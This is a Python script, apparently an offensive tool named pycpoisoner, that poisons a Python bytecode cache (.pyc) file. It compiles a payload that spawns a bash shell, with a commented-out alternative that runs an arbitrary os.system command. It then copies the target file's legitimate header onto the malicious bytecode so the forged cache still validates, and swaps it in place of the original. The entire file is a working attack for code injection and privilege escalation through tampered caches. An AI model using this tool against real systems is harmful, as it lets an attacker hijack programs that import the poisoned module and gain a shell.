import compileall
import random
import string
import sys
from pathlib import Path

if len(sys.argv) < 2:
    print("Usage: python pycpoisoner.py <path/to/file>")
    sys.exit(1)

def random_name():
    characters = string.ascii_letters + string.digits

    name = [random.choice(characters) for _ in range(8)]

    return ''.join(name)+'.py'

def get_python_version(magic_byte: str) -> str:
    magic_to_version = {
        3320: "3.5",
        3330: "3.5",
        3340: "3.5",
        3350: "3.5",
        3351: "3.5.2",
        3360: "3.6",
        3361: "3.6",
        3370: "3.6",
        3371: "3.6",
        3372: "3.6",
        3373: "3.6",
        3375: "3.6",
        3376: "3.6",
        3377: "3.6",
        3378: "3.6",
        3379: "3.6",
        3390: "3.7",
        3391: "3.7",
        3392: "3.7",
        3393: "3.7",
        3394: "3.7",
        3400: "3.8",
        3401: "3.8",
        3410: "3.8",
        3411: "3.8",
        3412: "3.8",
        3413: "3.8",
        3420: "3.9",
        3421: "3.9",
        3422: "3.9",
        3423: "3.9",
        3424: "3.9",
        3425: "3.9",
        3430: "3.10",
        3431: "3.10",
        3432: "3.10",
        3433: "3.10",
        3434: "3.10",
        3435: "3.10",
        3436: "3.10",
        3437: "3.10",
        3438: "3.10",
        3439: "3.10",
        3495: "3.11",
        3531: "3.12",
        3571: "3.13",
    }
    version_number_int = int.from_bytes(bytes.fromhex(magic_byte), "little")
    return magic_to_version.get(version_number_int)

FILE = Path(sys.argv[1])
EVIL_CODE = '''import pty
pty.spawn("/bin/bash")
'''

# EVIL_CODE = '''import os
#os.system("<command here>")
#'''

with open(FILE, "rb") as file:
    bytes_file = [bytes([b]).hex() for b in file.read()]

FILE_HEADER = ''.join(bytes_file[0:16])

MAGIC_BYTES = bytes_file[0:4]
BIT_FIELD = bytes_file[4:8]

print(f"[+] Reading file header: {FILE_HEADER}")

version_number = get_python_version(''.join(MAGIC_BYTES[0:2]))
if not version_number:
    print("[-] Not a .pyc file")
    print("[-] Exiting")
    exit()

print(f"[+] Detected Python Version: {version_number}")

if all(byte == '00' for byte in BIT_FIELD):
    print("[+] Detected Timestamp-Based .pyc file")
else:
    print("[-] Detected Hash-Based .pyc file")
    print("[-] Exiting")
    exit()

# Generate a temporary Python source file, compile it to bytecode (.pyc), then remove the source
temp_file = Path(f"./{random_name()}")
with open(temp_file, "w") as file:
    file.write(EVIL_CODE)

print("[+] Compiling Malicious .pyc")
compileall.compile_file(temp_file, quiet=1)
temp_file.unlink()

# Identify the generated .pyc file and overwrite its header with the extracted one
evil_pyc = list(Path("./__pycache__").iterdir())[0]
data = bytes.fromhex(FILE_HEADER)

print("[+] Writing Legitimate File Header to the Malicious .pyc")
with open(evil_pyc, "r+b") as file:
    file.seek(0)
    file.write(data)

# Deleting the original cache file and replacing it with the malicious one
FILE.unlink()
Path(evil_pyc).replace(FILE)

Path("__pycache__").rmdir()

print("[+] Cache File successfully poisoned!")
